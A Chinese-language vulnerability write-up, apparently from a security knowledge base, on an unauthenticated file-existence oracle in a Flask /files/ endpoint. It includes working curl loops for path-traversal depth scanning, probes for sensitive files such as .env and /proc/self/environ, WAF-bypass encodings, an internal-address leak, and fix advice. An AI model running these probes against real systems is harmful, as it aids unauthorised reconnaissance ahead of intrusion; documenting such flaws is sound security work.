# 自研 Flask 静态媒体服 /files/ 的未认证「存在性 oracle」（路径穿越被 safe_join 阻断，但 exists 判定先执行）

## 1. 前置条件
- 目标有 `GET /files/<filename>` 下载端点，无需账号 / Cookie / Token。
- 后端是 Flask + Werkzeug 的 `send_from_directory`（或等价实现），且处理器在调用它**之前**先做了一次
  `os.path.exists(os.path.join(UPLOAD_ROOT, filename))` 之类的判定。
- 全程只读 GET；除 `//` 归一化探测外无副作用。

## 2. 原理（为什么 500/404 能当 oracle）
文件名未规范化时 `../` 可以逃出上传根：
1. 若解析后的绝对路径**存在** → 继续调用 `send_from_directory`；
2. `send_from_directory` 内部 `safe_join` 发现穿越 → 抛 `werkzeug.exceptions.NotFound`；
3. 该异常没被局部捕获，落到框架 catch-all 处理器 → 被包成 **500 JSON**；
4. 若路径**不存在** → 直接走自定义的 **404 文本** 分支。
于是「500 vs 404」= 「存在 vs 不存在」，但**内容永远读不到**。价值在于确认敏感文件存在、为后续利用
（配置文件、备份、虚拟环境、日志）提供落点，而不是直接拿数据。

## 3. 复现步骤

### 3.1 扫深度（必做，否则全是假阴性）
上传根到 `/` 的层数未知；层数不够时 `..` 序列消解后仍落在 upload root 里，结果恒为 404。

```bash
T=https://<TARGET>
for d in 1 2 3 4 5 6 7 8 9; do
  p=$(printf '..%%2f%.0s' $(seq 1 $d))
  code=$(curl -sS -o /dev/null -w '%{http_code}' --path-as-is --noproxy '*' "$T/files/${p}etc%2fhostname")
  echo "depth=$d -> $code"
done
```
出现 `500` 的那个 depth 就是正确穿越深度（本例为 5）。

### 3.2 二值对照（成立判据）
```bash
# 存在 → 500 JSON
curl -sS -i --path-as-is --noproxy '*' \
  '$T/files/..%2f..%2f..%2f..%2f..%2fetc%2fhostname'
# HTTP/2 500
# {"error":"404 Not Found: The requested URL was not found ...","message":"Error retrieving file: ../../../../../etc/hostname","success":false}

# 不存在 → 404 文本
curl -sS -i --path-as-is --noproxy '*' \
  '$T/files/..%2f..%2f..%2f..%2f..%2fetc%2fnope_zzz_918273'
# HTTP/2 404
# File: ../../../../../etc/nope_zzz_918273 not found
```
> 500 响应里的 `error` 文案是框架错误对象（"404 Not Found: ..."），**不要**误读成 HTTP 404；
> 以外层状态码 + `message` 里的原样输入为准。

### 3.3 批量判定敏感文件（只判存在）
同一 depth 下逐个替换末段：
```bash
for f in etc%2fpasswd etc%2fhostname proc%2fself%2fenviron app%2f.env app%2fapp.py \
         app%2fwsgi.py app%2frequirements.txt app%2fdocker-compose.yml .env config.py run.py; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' --path-as-is --noproxy '*' \
    "$T/files/$(printf '..%%2f%.0s' $(seq 1 5))$f")
  echo "$code  $f"
done
```
判读：`500`=存在，`404`=不存在（本例 `/app/.env`、`/app/app.py`、`/app/wsgi.py`、
`/app/requirements.txt`、`/app/docker-compose.yml`、`/etc/passwd`、`/proc/self/environ` 均 500；
`/app/config.py`、`/app/run.py`、`/.env` 为 404）。

### 3.4 顺带泄露后端监听地址
```bash
curl -sS -D - -o /dev/null --noproxy '*' "$T/files//etc/hostname"
# HTTP/2 308
# Location: http://localhost:5000/files/etc/hostname
```
`//` 触发 Werkzeug `merge_slashes` 308，Location 用后端自己的 host → 暴露反向代理背后的
真实监听地址（gunicorn/Flask 常为 127.0.0.1:5000），可判断是否有未暴露的内网面板同端口。

## 4. 判据汇总
| 外层状态码 | body 特征 | 结论 |
|---|---|---|
| 500 | JSON，含 `Error retrieving file: <原样输入>` | 该绝对路径**存在** |
| 404 | 文本 `File: <原样输入> not found` | 该绝对路径**不存在** |
| 200 | 文件内容 | safe_join 缺失 → 任意文件读，立即升级 |
| 400/403/302/其他 | — | 深度或编码不对，**不可**判为不存在 |
| 308 | Location 含 `localhost:5000` 类地址 | 附带内网地址泄露 |

## 5. 常见失败原因
1. **深度不对**：`..` 不够 → 恒 404；`..` 过多在部分实现会先被规范化后再判定，也恒 404。必须先扫 depth。
2. **CDN/WAF 归一化 `%2f`**：前置 nginx/Cloudflare 把 `%2f` 解码并消解 `..` → 全 404；改试
   `..%252f`（双重编码）、`..%5c`（反斜杠，Windows 后端）、大小写 `%2F`。
3. **实现不同**：有的站点直接 `safe_join` 不打 exists，会恒定 404 —— 此时只是没有 oracle，不代表端点不存在。
4. **代理污染**：本机 HTTP(S)_PROXY 会改写请求或返回代理页，必须 `--noproxy '*'`；`--path-as-is` 防止 curl 自行消解 `..`。
5. **把 500 当失败**：这里的 500 是「存在」的正信号，务必按 body 文案判读。

## 6. 关联
- 同一目标同一端点还存在 **404 处理器未转义文件名 → 反射型 HTML 注入**（见知识库条目
  `static-files-404-handler-filename-reflect-html-injection`，id 660）。两个洞共用 `/files/` 入口，
  但判据不同（那条靠 404 body 回显 `<b>` 等标签）。

## 7. 修复建议
`os.path.exists` 与 `send_from_directory` 都要在规范化（`os.path.realpath` + 前缀校验）之后执行；
catch-all 不要返回内部错误细节（`error`/`message` 里回显原样输入会持续放大 oracle）。